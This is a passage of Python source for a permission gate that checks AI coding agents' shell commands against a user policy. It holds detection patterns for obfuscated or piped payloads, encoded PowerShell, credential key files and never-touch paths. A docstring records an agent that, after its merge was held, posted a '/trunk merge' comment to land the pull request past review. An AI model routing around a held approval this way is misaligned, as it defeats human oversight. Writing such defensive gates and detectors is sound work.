    """Whether a step the rules keep for the user goes to the orchestrator's second look before the user's card.
    where: the thread's folder, title and place (unused here; see live_step)."""
    pol = pol or load()
    if not SECOND_LOOK or pol["preset"] == "strict" or not classes or any(c in NO_SECOND_LOOK for c in classes):
        return False
    parts = [p.strip() for p in PARTS.split(command or "") if p.strip()]
    return not any(p.search(part) for pats in pol["commands"].values() for p in pats for part in parts)


def live_step(command: str, where: str, pol: dict[str, Any] | None = None) -> bool:
    """The step names one of the user's production systems, or its thread is about one (where: the thread's folder,
    title and place; a thread about a live system counts also when its commands don't name it)."""
    return prod_name(f"{command}\n{where}", pol or load())


# ---- Commands the rules can't read ------------------------------------------------------------------------------------
# The rules above read what a command says. A command whose program, subcommand or payload is made up only when it runs
# (a variable holding the program, eval, a decoded payload piped into a shell, a script written and run in the same
# line) says nothing they can read, and would pass as the agent's own step. Such a command is unknown, not harmless:
# it gets the class "flagged-step" (the steps the agent's own safety check stops), at the tier the policy gives it.
_DYN = r"(?:\$\{?[A-Za-z_@*#?!]|\$\(|`|%\w+%)"                      # $x ${x} $( ` %X%: expanded when the line runs
UNREAD_CALL = re.compile(r"""(?is)^(?:[&.]\s*\(\s*\$|\(\s*\$\w+\)\s+\S|(?:[&.]\s*)?["']?(?:\$\{?[A-Za-z_]\w*\}?|\$\(|`|%\w+%))""")      # the program is one of them
UNREAD_ASSIGN = re.compile(r"(?s)^\$[\w:.{}]+\s*(?:[-+*/%]?=|\+\+|--|\.|\[)")      # $x = 1, $x++, $x.Name, $x[0] (PowerShell)
UNREAD_SUB = re.compile(r"(?i)^(?:git|gh|docker|docker-compose|podman|kubectl|az|aws|gcloud|terraform|tofu|helm|npm|pnpm|yarn)$")
UNREAD_EVAL = re.compile(r"""(?is)^(?:eval|iex|invoke-expression)\b\s*(?:(?!["'])\S|"[^"]*[$`])""")   # eval/iex of anything but plain quoted text
UNREAD_OPERATORS = {"in", "-eq", "-ne", "-gt", "-ge", "-lt", "-le", "-like", "-notlike", "-match", "-notmatch", "-contains",
                    "-notcontains", "-in", "-notin", "-and", "-or", "-xor", "-is", "-isnot", "-as", "-replace", "-split", "-join",
                    "-f", "+", "-", "*", "/", "=", "==", "!=", "<", ">", "|"}       # $a -eq 1, foreach ($l in $a): an expression
UNREAD_SCRIPTS = ("bash", "sh", "zsh", "dash", "ksh", "powershell", "pwsh", "python", "python3", "py", "node", "nodejs", "ruby", "perl", "cmd")
UNREAD_PIPED = re.compile(r"(?i)\|\s*(?:sudo\s+)?(?:(?:[\w./\:-]*[\/])?(?:ba|z|da|k)?sh|python[\d.]*|py|node|nodejs|perl|ruby|"
                          r"pwsh|powershell|cmd|iex|invoke-expression)(?:\.exe)?(?:\s+(?:-s|-|-i|-noprofile|-command\s+-))*\s*(?:$|[;&|)\n])")
UNREAD_ENC = re.compile(r"(?i)^(?:[\w./\:-]*[\/])?(?:powershell|pwsh)(?:\.exe)?\s+(?:.*\s)?-e(?:nc|ncodedcommand|c)?\s")
UNREAD_SHELL_C = re.compile(r"""(?is)^(?:[\w./\:-]*[\/])?(?:ba|z|da|k)?sh(?:\.exe)?\s+(?:-\w+\s+)*-\w*c\s+["']?""" + _DYN)
UNREAD_CODE = re.compile(r"(?is)\b(?:exec|eval|Function|compile)\s*\(.*(?:b64decode|base64|atob|fromhex|unhexlify|Buffer\.from|decode\s*\()"
                         r"|(?:b64decode|base64|atob|fromhex|unhexlify|Buffer\.from)\b.*\b(?:exec|eval|Function|compile)\s*\(")
# inline code that starts a program, and ways to build text out of parts: "gi" + "t", f"{x}", "%s" % x, .format(), .join(),
# a template literal, a Ruby or Perl interpolation. A call whose words are all literals is read as it stands (spelled_commands)
UNREAD_STARTS = re.compile(r"(?i)\b(?:subprocess\.\w+|os\.(?:system|popen|exec\w*|spawn\w*)|Popen|child_process\.\w+|execSync|spawnSync|spawn|exec|"
                           r"execFile|Deno\.Command|Bun\.spawn|system|popen|shell_exec|passthru|Kernel\.system|IO\.popen|Open3\.\w+)\s*\(")
UNREAD_LITERAL = re.compile(r"""(["'])(?:\\.|(?!\1)[^\\])*\1""", re.S)       # a '...' or "..." literal: its content is masked before reading
UNREAD_INTERPOLATED = re.compile(r"\$\{|#\{")                            # a template literal or a Ruby string with a hole in it (read as written)
UNREAD_BUILT = re.compile(r"""["']\s*(?:\+|\*\s*\d|\.(?=\s*["'])|%\s*[(\w"'])|(?:\+|(?<!\.)\.|\d\s*\*)\s*["']"""
                          r"""|\b(?:[fF][rR]?|[rR][fF])["']|\.format\s*\(|\.join\s*\(|\bchr\s*\(|\bfromCharCode\s*\(|\bbytes\.fromhex\s*\(""")
UNREAD_NAME = re.compile(r"(?:^|[;\n{(]|\b(?:const|let|var|my)\s)\s*(?P<name>[A-Za-z_$][\w$]*)\s*(?::\s*[\w.\[\], |]+?)?\s*"
                         r"(?P<op>[-+*/%.]?)=(?!=)\s*(?P<value>[^;\n]+)")     # x = ..., x: str = ..., x += ...
UNREAD_PAREN_PROGRAM = re.compile(r"""^\(\s*["'][^)]*(?:["']\s*\+|\+\s*["']|["']\s*-f\s)""")     # & ('gi' + 't') push
UNREAD_WRITE = re.compile(r"""(?i)(?:>>?|\btee\s+(?:-a\s+)?|\b(?:set|add)-content\s+(?:-(?:literal)?path\s+)?|\bout-file\s+(?:-filepath\s+)?)"""
                          r"""\s*["']?([^\s"'|;&<>()]+)""")
UNREAD_NOT_A_FILE = ("/dev/null", "$null", "nul", "-")


def _masked(code: str) -> str:
    """Code with the content of its '...' and "..." literals taken out: what stands between them is what builds text
    ('%h' is a literal, 'a %s' % x is a formatting)."""
    return UNREAD_LITERAL.sub(lambda m: m.group(1) * 2, code)


def _is_built(text: str) -> bool:
    return bool(UNREAD_INTERPOLATED.search(text) or UNREAD_BUILT.search(_masked(text)))


def _names(text: str, names: set[str]) -> bool:
    """The text, outside its literals, names one of these variables."""
    masked = _masked(text)
    return any(token in names for token in re.findall(r"[\w$]+", masked))


def _builds_a_command(code: str) -> bool:
    """Inline code starts a program and builds what it starts out of parts: the call's own arguments are built, or
    they name a variable that was (also one typed (b: str = ...), extended (b += ...) or copied from another)."""
    if not UNREAD_STARTS.search(code):
        return False
    if len(code) > 65536:
        return True
    # Propagate each dependency once, even in a cycle or a reversed chain.
    copies: dict[str, set[str]] = {}
    built: set[str] = set()
    for m in UNREAD_NAME.finditer(code):
        name, op, value = m.group("name", "op", "value")
        if _is_built(value) or (op and re.search(r"""["']""", value)):
            built.add(name)
        for token in re.findall(r"[\w$]+", _masked(value)):
            copies.setdefault(token, set()).add(name)
    pending = list(built)
    while pending:
        for name in copies.get(pending.pop(), ()):
            if name not in built:
                built.add(name)
                pending.append(name)
    for count, call in enumerate(UNREAD_STARTS.finditer(code)):
        if count >= 64:
            return True
        args = code[call.end() - 1:_close(code, call.end() - 1) + 1]
        if _is_built(args) or _names(args, built):
            return True
    return False


def unreadable(command: str) -> str:
    """Why the rules can't read what this command runs ('' when they can): its program, or its subcommand for git, gh,
    docker and the like, stands in a variable or a substitution; it is eval/iex of something not written out; a
    decoded or downloaded payload goes into a shell; a shell or PowerShell takes a command made up at run time or
    encoded; inline code decodes what it runs; or it writes a script file and runs it in the same line. A variable as
    an ordinary argument (git push origin $BRANCH) is read as written."""
    text = _plain(command or "")
    if UNREAD_PIPED.search(text):
        return "a payload is piped into a shell or interpreter"
    written: set[str] = set()
    for m in UNREAD_WRITE.finditer(text):
        target = m.group(1)
        if target.lower() not in UNREAD_NOT_A_FILE and not target.startswith("&"):
            written.add(re.split(r"[\\/]", target)[-1].lower())
    for piece in dict.fromkeys(_started(text)):
        raw = piece.strip()
        seg = _bare(piece, wide=True) or raw
        words = _words(seg)
        prog = _prog(words)
        if UNREAD_EVAL.match(raw):
            return "eval of text made up when the command runs"
        for form in (raw, seg):
            if UNREAD_CALL.match(form) and not UNREAD_ASSIGN.match(form.lstrip("&. \"'")) and (
                    [w for w in _words(form)[1:2] if w not in ("}", ")", ";") and w.lower() not in UNREAD_OPERATORS] or not form.lstrip("&. ").startswith(("$", '"$', "'$"))):
                return "its program is a variable or a substitution"
        if UNREAD_ENC.match(seg):
            return "PowerShell is given an encoded command"
        if UNREAD_SHELL_C.match(seg) or UNREAD_SHELL_C.match(raw):
            return "a shell is given a command made up when the command runs"
        if UNREAD_SUB.match(prog) and len(words) > 1 and re.match(r"^[\"']?" + _DYN, words[1]):
            return f"the subcommand of {prog} is a variable or a substitution"
        if UNREAD_PAREN_PROGRAM.match(raw):
            return "its program is built from parts"
        code = _code_of(piece)
        if code and UNREAD_CODE.search(code):
            return "inline code decodes what it runs"
        if code and _builds_a_command(code):
            return "inline code builds the command it starts from parts"
        rawwords = _words(raw)
        if written and (_prog(rawwords) in UNREAD_SCRIPTS or raw.startswith(("./", ".\\", "&", "source ", ". ")) or seg.startswith(("./", ".\\"))):
            ran = [re.split(r"[\\/]", w.strip("\"'"))[-1].lower() for w in (rawwords if _prog(rawwords) in UNREAD_SCRIPTS else rawwords[:1])]
            if written & set(ran):
                return "a script file is written and run in the same command"
    return ""


def command_verdict(command: str, cwd: str = "", granted: dict[str, str] | None = None,
                    own_branches: Any = ()) -> Verdict:
    """What the policy says about one shell command. granted: classes that hold a go-ahead for this thread right now
    (class -> "user" or "orchestrator"). own_branches: the branches the thread created or pushed in its own runs
    (deleting or force-pushing one is its own clean-up; main, release and production names never are)."""
    token = OWN_BRANCHES.set(frozenset(b for b in own_branches or () if b))
    try:
        return _command_verdict(command, cwd, granted)
    finally:
        OWN_BRANCHES.reset(token)


# ---- never_touch: the user's paths no agent writes ----------------------------------------------------------------------
# One list (policy.json, never_touch), compiled in four places: Claude's own deny rules (agents.edit_rules: the CLI
# enforces them before any hook), the file check of Pi / Antigravity / Codex (pi_gate.py, which holds the same matcher,
# kept equal by tests), a Codex thread whose folder holds a listed path (it runs read-only: Codex has no per-path deny),
# and the command check below, which refuses a shell command that names a listed path. That last one is a speed bump
# only: a command built when it runs escapes it. Only the user's browser changes the list (save(), behind /api/policy,
# which no agent may call). A rule is a glob or {"glob", "read", "match", "not_match"}. The glob starts with "/", "~/",
# a drive ("c:/") or "**/"; `*` stays inside one folder, `**` crosses folders, `?` is one letter, `dir/**` is everything
# inside dir. match / not_match are example paths the rule must (not) cover; they run at every load and in CI.
# (This file is loaded alone, as a copy, by the command hook: the code stays here, not in a module of its own.)

NT_SCAN_LIMIT = 20000            # entries looked at when a "**/name" rule is searched for in a thread's folder
NT_SKIP = {".git", "node_modules", ".venv", "__pycache__"}


def _nt_fold(s: str) -> str:
    return s.lower() if os.name == "nt" else s


def _nt_home() -> str:
    return _nt_fold(os.path.expanduser("~").replace("\\", "/").rstrip("/"))


def never_spelled(path: str, cwd: str = "", resolve: bool = True) -> str:
    """A path in one spelling: absolute, forward slashes, no `..`, links resolved as far as they exist (resolve=False:
    the path as it was named, the link not followed)."""
    s = str(path or "").strip().strip("\"'")
    if not s:
        return ""
    s = re.sub(r"\$\{?(?:HOME|USERPROFILE)\}?(?=/|\\|$)", "~", s)

    def windows_folder(match: re.Match[str]) -> str:
        name = (match[1] or match[2]).upper()
        return os.environ.get(name) or ("~" if name == "USERPROFILE" else match[0])

    s = re.sub(r"(?i)^(?:%(USERPROFILE|APPDATA|LOCALAPPDATA)%|\$env:(USERPROFILE|APPDATA|LOCALAPPDATA))(?=/|\\|$)",
               windows_folder, s).replace("\\", "/")
    p = pathlib.Path(os.path.expanduser(s))
    if not p.is_absolute():
        p = pathlib.Path(cwd or ".") / p
    if resolve:
        try:
            p = p.resolve()
        except (OSError, RuntimeError):
            pass
    return _nt_fold(os.path.normpath(str(p)).replace("\\", "/"))


def never_forms(path: str, cwd: str = "") -> list[str]:
    """The spellings a rule is held against: where the path really lies (links followed) and where it was named (a path
    under a listed folder that is a link to somewhere else is still that folder's)."""
    forms = [never_spelled(path, cwd), never_spelled(path, cwd, resolve=False)]
    return [f for i, f in enumerate(forms) if f and f not in forms[:i]]


def _nt_glob(glob: str) -> str:
    """The glob with `~` and a drive in one spelling; '' when it is not absolute (or `**/`)."""
    g = glob.strip().replace("\\", "/")
    if g.startswith("~/"):
        g = _nt_home() + g[1:]
    if re.match(r"^[A-Za-z]:/", g):
        g = g[0].lower() + g[1:]
    elif os.name == "nt" and g.startswith("/") and not g.startswith("//"):
        g = os.path.splitdrive(os.getcwd())[0].replace("\\", "/") + g      # "/srv/x" is on the current drive, as a path resolves
    if g.startswith(("/", "**/")) or re.match(r"^[A-Za-z]:/", g):
        return _nt_fold(g)
    return ""


def _nt_regex(glob: str) -> re.Pattern[str] | None:
    g = _nt_glob(glob)
    # everything: the root, or a whole drive (on Windows "/**" is "c:/**"), however it is spelled
    if not g or g in ("**/**", "**/*") or re.fullmatch(r"(?:[a-z]:)?/\*\*(?:/\*)?", g):
        return None                                  # everything: not a rule, a mistake
    out, i = "", 0
    while i < len(g):
        if g.startswith("**/", i):
            out += "(?:.*/)?"
            i += 3
        elif g.startswith("/**", i) and i + 3 == len(g):
            out += "/.*"
            i += 3
        elif g.startswith("**", i):
            out += ".*"
            i += 2
        elif g[i] == "*":
            out += "[^/]*"
            i += 1
        elif g[i] == "?":
            out += "[^/]"
            i += 1
        else:
            out += re.escape(g[i])
            i += 1
    return re.compile("^" + out + "$", 0 if os.name != "nt" else re.I)


def never_parse(raw: Any) -> tuple[list[dict[str, Any]], list[str]]:
    """The user's list as rules, and what is wrong with it. A rule that can't be read is left out; a rule whose own
    examples don't hold stays in force (it protects more than it should rather than less) and is named."""
    problems: list[str] = []
    rules: list[dict[str, Any]] = []
    if raw is None:
        return rules, problems
    if not isinstance(raw, list):
        return rules, ["never_touch must be a list of path globs"]
    for item in raw:
        e = {"glob": item} if isinstance(item, str) else item
        if not isinstance(e, dict) or not isinstance(e.get("glob"), str) or not e["glob"].strip():
            problems.append(f"never_touch: {item!r} is not a path glob or an object with a glob")
            continue
        glob = e["glob"].strip()
        rx = _nt_regex(glob)
        if rx is None:
            problems.append(f"never_touch: {glob!r} must start with /, ~/, a drive letter or **/, and not cover everything")
            continue
        ex: dict[str, list[str]] = {}
        for k in ("match", "not_match"):
            v = e.get(k)
            ex[k] = [x.strip() for x in v if isinstance(x, str) and x.strip()] if isinstance(v, list) else []
        rule = {"glob": glob, "read": e.get("read") is True, **ex}
        for k, want in (("match", True), ("not_match", False)):
            for x in ex[k]:
                if any(_nt_covers({"glob": glob}, f) for f in never_forms(x)) != want:
                    problems.append(f"never_touch: {glob!r} {'does not cover' if want else 'covers'} its {k} example {x}")
        rules.append(rule)
    return rules, problems


def _nt_globs(glob: str) -> list[str]:
    """The glob, and again with its folder part where it really lies when that is a link (a rule for a folder that is a
    link to another folder holds for both names). Absolute globs only."""
    g = _nt_glob(glob)
    if not g or g.startswith("**/"):
        return [glob]
    cut = re.search(r"[*?]", g)
    head = g[:cut.start()].rsplit("/", 1)[0] if cut else g
    real = never_spelled(head) if head else ""
    out = [glob]
    if real and real != head:
        out.append(real + g[len(head):])
    return out


def _nt_covers(rule: dict[str, Any], path: str) -> bool:
    for g in _nt_globs(rule["glob"]):
        rx = _nt_regex(g)
        if rx and rx.match(path):
            return True
    return False


def never_hit(rules: list[dict[str, Any]], path: str, cwd: str = "", reading: bool = False) -> dict[str, Any] | None:
    """The rule that forbids this path ('' / no rule: None). A write is forbidden by every rule, a read by those that say read."""
    forms = never_forms(path, cwd)
    for r in rules:
        if (not reading or r.get("read")) and any(_nt_covers(r, f) for f in forms):
            return r
    return None


def never_names(rules: list[dict[str, Any]], command: str, cwd: str = "") -> dict[str, Any] | None:
    """The rule a shell command names: any word of it (also after `=`, `>` or `<`) that is a listed path, or a folder
    that holds one (`rm -r ~/keep` for `~/keep/**`). A speed bump: a path made up when the command runs is not seen."""
    if not rules:
        return None
    for seg in segments(command):
        words = _words(seg)
        for i, w in enumerate(words):
            after_redirect = (i > 0 and words[i - 1].rstrip("0123456789&").endswith(">")) or w.startswith(">")
            for part in {w, *re.split(r"[=<>]", w)}:
                if not part or (part.startswith("-") and "/" not in part):
                    continue
                # a bare word ("grep -r .env src/") is a path when it is written to or it is a file of the folder
                if "/" not in part and "\\" not in part and not part.startswith("~") and not after_redirect \
                        and not os.path.lexists(os.path.join(cwd or ".", part)):
                    continue
                for cand in (part, part.rstrip("/") + "/_"):
                    r = never_hit(rules, cand, cwd)
                    if r:
                        return r
    return None


def _nt_head(glob: str) -> str:
    g = _nt_glob(glob)
    cut = re.search(r"[*?]", g)
    head = g[:cut.start()] if cut else g
    return head.rsplit("/", 1)[0] if cut or not head.endswith("/") else head.rstrip("/")


def never_folder_holds(rules: list[dict[str, Any]], cwd: str) -> dict[str, Any] | None:
    """The rule whose path is in this folder: the folder is inside one, or one lies under it (a limited look for the
    `**/name` kind). A Codex thread there runs read-only."""
    base = never_spelled(cwd)
    if not base or not rules:
        return None
    for r in rules:
        if _nt_covers(r, base) or _nt_covers(r, base.rstrip("/") + "/_"):
            return r
        g = _nt_glob(r["glob"])
        if g.startswith("**/"):
            continue
        head = _nt_head(r["glob"])
        if head == base or head.startswith(base.rstrip("/") + "/"):
            return r
    deep = [r for r in rules if _nt_glob(r["glob"]).startswith("**/")]
    if not deep:
        return None
    seen = 0
    for root, dirs, files in os.walk(base):
        dirs[:] = [d for d in dirs if d not in NT_SKIP]
        for n in [*dirs, *files]:
            seen += 1
            if seen >= NT_SCAN_LIMIT:
                return deep[0]  # incomplete scan: keep the folder read-only
            p = _nt_fold(os.path.join(root, n).replace("\\", "/"))
            for r in deep:
                if _nt_covers(r, p) or _nt_covers(r, p + "/_"):
                    return r
    return None


def never_claude_rules(rules: list[dict[str, Any]]) -> list[str]:
    """Claude's deny rules: Edit(...) for every rule (it covers every tool that writes a file), Read(...) where it reads."""
    out: list[str] = []
    for r in rules:
        for glob in _nt_globs(r["glob"]):            # (a folder that is a link: both names)
            g = _nt_glob(glob)
            if g.startswith("**/"):
                spec = g
            elif re.match(r"^[a-z]:/", g):
                spec = "//" + g[0] + g[2:]
            else:
                spec = "/" + g
            # (a literal "~/..." was turned into the home folder: an absolute path reads the same to Claude)
            for rule in (f"Edit({spec})", *([f"Read({spec})"] if r.get("read") else [])):
                if rule not in out:
                    out.append(rule)
    return out


def never_gate_rules(rules: list[dict[str, Any]]) -> list[dict[str, Any]]:
    """What pi_gate.py gets: each glob in its absolute, lower-cased-on-Windows form, and whether it holds for reads."""
    return [{"glob": _nt_glob(g), "read": bool(r.get("read"))} for r in rules for g in _nt_globs(r["glob"])]


WATCH_MIN_INTERVAL = 15       # seconds: `gh run watch` asks GitHub this often at most (its default is 3 s: 13 Dec, the limit ran out)
_WATCH_INTERVAL = re.compile(r"(?:^|\s)(?:--interval|-i)(?:[=\s]+|(?=\d))(\d+)(?!\d)")


def unbounded_watch(command: str) -> str:
    """'' or why a `gh run watch` in the command is refused: without --interval it asks GitHub every 3 seconds for as
    long as the run goes, and every thread shares one account's limit."""
    for seg in segments(command):
        seg = _bare(seg, wide=True)                  # timeout 600 gh ..., env X=1 gh ..., nohup gh ..., bash -c 'gh ...'
        w = _words(seg)
        if not w or _prog(w) != "gh":
            continue
        for i in range(len(w) - 1):
            if w[i] == "run" and w[i + 1] == "watch":
                every = _WATCH_INTERVAL.findall(seg)        # gh keeps the last one: `--interval 30 --interval 3` polls every 3 s
                if not every or int(every[-1]) < WATCH_MIN_INTERVAL:
                    return (f"`gh run watch` without --interval asks GitHub every 3 seconds and spends the one limit every "
                            f"thread shares: add `--interval 30` (at least {WATCH_MIN_INTERVAL}), e.g. "
                            f"`gh run watch <id> --exit-status --interval 30`")
    return ""


def _has_trunk_merge_line(body: str) -> bool:
    for line in body.splitlines():
        # Git Bash rewrites an argument that starts with / ("/trunk merge" -> "C:/Program Files/Git/trunk merge")
        line = re.sub(r"(?i)^\s*[a-z]:/program files/git(?=/trunk\b)", "", line)
        tokens = line.lower().split()
        if len(tokens) >= 2 and tokens[0] == "/trunk" and tokens[1] == "merge":
            return True
    return False


def _trunk_merge_request(words: list[str], raw: str = "") -> bool:
    """The words of one command are an agent's own merge request to the Trunk queue: a pull request comment, through
    `gh pr comment` or the REST comments API, whose body has a `/trunk merge` line (`--direct` too). It is the same
    merge step as `gh pr merge --admin` (merge-pr and skip-checks): Trunk lands the pull request past the review the
    branch requires, by its own squash (22 Dec: an agent whose admin merge was held posted `/trunk merge` instead, and
    the queue landed the pull request outside the board's merge path). Only the board submits to Trunk
    (mergequeue.land); an agent's request is refused (AGENT_TRUNK_REFUSED)."""
    if _prog(words) != "gh" or len(words) < 3:
        return False
    if words[1] == "api" and raw:                 # a field is written `-f body="..."`: read it as the shell does
        try:
            split = shlex.split(raw)
        except ValueError:
            split = []
        if split and _prog(split) == "gh":
            words = split
    bodies: list[str] = []
    rest = iter(words[3:] if words[1:3] == ["pr", "comment"] else words[2:])
    if words[1:3] == ["pr", "comment"]:
        for w in rest:
            if w in ("--body", "-b"):
                bodies.append(next(rest, ""))
            elif w.startswith("--body="):
                bodies.append(w.partition("=")[2])
    elif words[1] == "api" and any(re.search(r"(?:^|/)issues/\d+/comments\b", w) for w in words[2:]):
        for w in rest:
            if w in ("-f", "-F", "--field", "--raw-field"):
                bodies.append(next(rest, "").removeprefix("body="))
            elif w.startswith(("--field=", "--raw-field=")):
                bodies.append(w.partition("=")[2].removeprefix("body="))
    return any(_has_trunk_merge_line(b) for b in bodies)


AGENT_TRUNK_REFUSED = (
    "The board refuses this: only the board submits a pull request to Trunk's queue, an agent never does. A "
    "`/trunk merge` comment is the same merge step as `gh pr merge --admin`, so use the board's merge path instead: a "
    "cloud thread ends its reply with a MERGE REQUEST line; on this PC, `gh pr merge <n> --admin --merge "
    "--match-head-commit <sha>` where the repository's admin-merge rule allows it. After a refused or held merge step "
    "there is no other route: it waits for its go-ahead.")


def _agent_trunk_request(command: str) -> bool:
    """Some part of the command is an agent's own merge request to the Trunk queue (_trunk_merge_request)."""
    if "trunk" not in (command or "").lower():
        return False
    return any(_trunk_merge_request(_words(_bare(part)), _bare(part)) for _plain, part, _whole in _parts(command))


def _trunk_refusal(command: str, cwd: str) -> str:
    """Check literal Trunk requests without granting permission for any other part of the command."""
    if "/trunk" not in command.lower():
        return ""
    for _plain, part, _whole in _parts(command):
        words = _words(_bare(part))
        if words[:3] != ["gh", "pr", "comment"] or "/trunk" not in part.lower():
            continue
        unknown = "The board cannot verify this Trunk request. Use a PR number and a green branch of your own."
        repo = ""
        selector = ""
        saw_trunk_merge = False
        args = iter(words[3:])
        for arg in args:
            if arg in ("-R", "--repo"):
                repo = next(args, "")
            elif arg in ("--body", "-b"):
                if _has_trunk_merge_line(next(args, "")):
                    saw_trunk_merge = True
            elif arg.isdecimal() and not selector:
                selector = arg
            else:
                if re.search(r"(?i)/trunk\s+merge\b", part):
                    return unknown
                break
        else:
            if not saw_trunk_merge:
                continue
            if not selector or os.getenv("GH_REPO") or os.getenv("GH_HOST"):
                return unknown
            if not repo and gh_target_is_identity(cwd):
                repo = repo_identity(cwd)
            if not repo or repo.lower() != repo_identity(cwd):
                return unknown
            info = _gh_json(["pr", "view", selector, "-R", repo, "--json", "headRefName,headRefOid,isCrossRepository"], cwd)
            if not isinstance(info, dict) or info.get("isCrossRepository") or not _on_branch(info.get("headRefName") or "", cwd):
                return unknown
            head = str(info.get("headRefOid") or "")
            if not HEAD_SHA.match(head):
                return unknown
            state, base = pr_check(selector, repo, cwd, head)
            if state != "green":
                return MERGE_REFUSED.get(state, unknown).format(base=base or "main")
    return ""


def _command_verdict(command: str, cwd: str, granted: dict[str, str] | None) -> Verdict:
    pol = load()
    # a broken policy.json fails closed on a cold cache (the closed policy, suspended) and on a warm one alike: the last
    # valid snapshot kept for the settings page is not what the user may mean now, so it is no go-ahead for a command
    if pol.get("suspended") or pol.get("problems"):
        return Verdict("refuse", ["flagged-step"], "Fix the invalid policy before running commands.", True)
    named = never_names(pol.get("never_touch") or [], command, cwd)
    if named:
        # the user's never-touch list (policy.json): no go-ahead moves it. A speed bump: a path made up when the
        # command runs is not seen; the file tools and the sandbox hold the rest (docs/never-touch.md)
        return Verdict("refuse", ["never-touch"], f"The command names {named['glob']}, which is on the user's never-touch "
                       "list: agents never touch it. Go on without it, and if your task needs it, name it under NEEDS YOU.", True)
    why_watch = unbounded_watch(command)
    if why_watch:
        return Verdict("refuse", ["gh-run-watch"], why_watch, True)
    if _agent_trunk_request(command):
        return Verdict("refuse", ["merge-pr", "skip-checks"], AGENT_TRUNK_REFUSED, True)
    why_trunk = _trunk_refusal(command, cwd)
    if why_trunk:
        return Verdict("refuse", ["merge-pr"], why_trunk, True)
    # Check location before script inspection, even for an old or dangling launcher.
    if cwd and "start-agent.sh" in command:
        changed_folder = False
        for piece in pieces(command, "sh"):
            if CD_TO.match(piece):
                changed_folder = True
                continue
            match = SCRIPT_RUN.match(SCRIPT_FRONT.sub("", piece, count=1).strip())
            if not match:
                continue
            raw = _unquote(match.group("path"))
            if pathlib.PurePath(raw).name != "start-agent.sh":
                continue
            try:
                root = pathlib.Path(cwd).resolve(strict=True)
                launcher = root / raw
                if (changed_folder or ".." in launcher.parts or launcher.resolve(strict=True) != launcher
                        or not launcher.is_relative_to(root) or not launcher.is_file()):
                    return Verdict("user", ["flagged-step"], "the launcher must be a regular file in the thread folder")
            except (OSError, RuntimeError, ValueError):
                return Verdict("user", ["flagged-step"], "cannot verify the project launcher")
    hits = classify_command(command, cwd, pol)
    # what the rules can't read is unknown, not harmless: a step of the agent's own safety check, decided every time
    # (no go-ahead for the kind covers it: the next command made up at run time says something else)
    flag = pol["tiers"].get("flagged-step", U)
    blind = unreadable(command) if flag != T else ""
    if not hits and not blind:
        return Verdict("none", [], "")
    granted = granted or {}
    ids = [h.cls for h in hits]
    if blind:
        ids.append("flagged-step")
    if not blind and set(ids) <= set(REPO_STEPS["admin-merge"]["classes"]) and "merge-pr" in ids:
        repo, state, base = _admin_merge(command, cwd, pol)
        if repo and state in MERGE_REFUSED:
            # behind its base, red or still running: no go-ahead makes this merge right (MERGE_REFUSED)
            return Verdict("refuse", ids, MERGE_REFUSED[state].format(base=base or "main"), True)
        # the rule read the merge without `2>&1` and its output filters; they are the only thing it took off
        if repo and clean(_without_output_filters(command), hits, granted, cwd):
            return Verdict("allow", ids, f"your rule for {repo}: " + REPO_STEPS["admin-merge"]["title"], True)
    need_user: list[str] = []
    need_orch: list[str] = []
    for h in hits:
        t = name_tier(h.cls, h.what, pol)
        ok = granted.get(h.cls)
        if not h.explicit and h.cls == "production" and granted.get("deploy-test"):
            # no environment named: a go-ahead for a test deploy covers it (the orchestrator knows where it goes)
            t, ok = pol["tiers"]["deploy-test"], granted["deploy-test"]
        if h.cls == "delete-data" and granted.get("own-cleanup"):
            # whether the thread itself made what it removes is a fact its history shows, not the command. The user's
            # go-ahead for the thread's own clean-up covers the removal. With the orchestrator's, the orchestrator
            # looks at each removal on the spot (steps.py): is this the thread's own leftover?
            t, ok = O, ("user" if granted["own-cleanup"] == "user" else None)
        if t == T or (ok == "user") or (ok == "orchestrator" and t == O):
            continue
        (need_user if t == U else need_orch).append(h.cls)
    titles = lambda cs: "; ".join(BY_ID[c].title for c in cs)
    is_clean = clean(command, hits, granted, cwd) and not blind
    if blind:
        (need_user if flag == U else need_orch).append("flagged-step")
    if need_user:
        why = "only you decide this: " + titles(need_user)
        return Verdict("user", ids, why + (f" (the board can't read what it runs: {blind})" if blind else ""), is_clean, tuple(need_user))
    if need_orch:
        why = "this needs the orchestrator's go-ahead first: " + titles(need_orch)
        return Verdict("orchestrator", ids, why + (f" (the board can't read what it runs: {blind})" if blind else ""), is_clean,
                       tuple(need_orch))
    # a go-ahead is the permission: the board lets the command through itself, as it does for the few classes it
    # may always let through. Only a command that is nothing but the matched steps and harmless glue, though
    went_ahead = [h.cls for h in hits if pol["tiers"].get(h.cls, U) != T and h.cls in BY_ID]
    if (went_ahead or all(BY_ID[h.cls].allow for h in hits)) and is_clean:
        return Verdict("allow", ids, ("it has a go-ahead: " + titles(went_ahead)) if went_ahead
                       else ("the policy allows it: " + titles(ids)), True)
    return Verdict("pass", ids, "", is_clean)


FILE_TOOLS = {"Write": "file_path", "Edit": "file_path", "MultiEdit": "file_path", "NotebookEdit": "notebook_path"}


SOURCE_FILE_SUFFIXES = {".py", ".pyi", ".js", ".jsx", ".mjs", ".cjs", ".ts", ".tsx", ".go", ".rs", ".c", ".h", ".cpp", ".hpp",
                       ".cs", ".java", ".kt", ".rb", ".php", ".swift", ".sh", ".ps1", ".ipynb"}
SSH_KEY_NAMES = {"id_rsa", "id_dsa", "id_ecdsa", "id_ed25519", "id_xmss", "id_ecdsa_sk", "id_ed25519_sk"}


def file_names_keys(path: str) -> bool:
    """Check credential paths without treating ordinary id_* source filenames as private keys."""
    name = posixpath.basename(path)
    stem, suffix = posixpath.splitext(name.lower())
    if stem.startswith("id_") and suffix in SOURCE_FILE_SUFFIXES and stem not in SSH_KEY_NAMES:
        path = posixpath.join(posixpath.dirname(path), "source" + suffix)
    return names_keys(path)


def _workspace_write(path: str, cwd: str, data_folder: str) -> bool:
    """Only exempt files below the thread's own checkout, in both spellings."""
    try:
        root = pathlib.Path(data_folder).absolute()
        base = pathlib.Path(cwd).absolute()
        real_root = root.resolve(strict=True)
        real_base = base.resolve(strict=True)
        relative = real_base.relative_to(real_root)
        if len(relative.parts) < 2 or relative.parts[0] not in ("clones", "scratch"):
            return False
        # Allow aliases of the data root while rejecting redirected workspaces.
        if base not in (real_base, root / relative) or ".." in path.replace("\\", "/").split("/"):
            return False
        target = base / path
        resolved = target.resolve()
        if base not in target.parents or real_base not in resolved.parents:
            return False
        # The file tools use literal paths. Reject ambiguous spellings and hard links to other files.
        if resolved != pathlib.Path(never_spelled(path, cwd)):
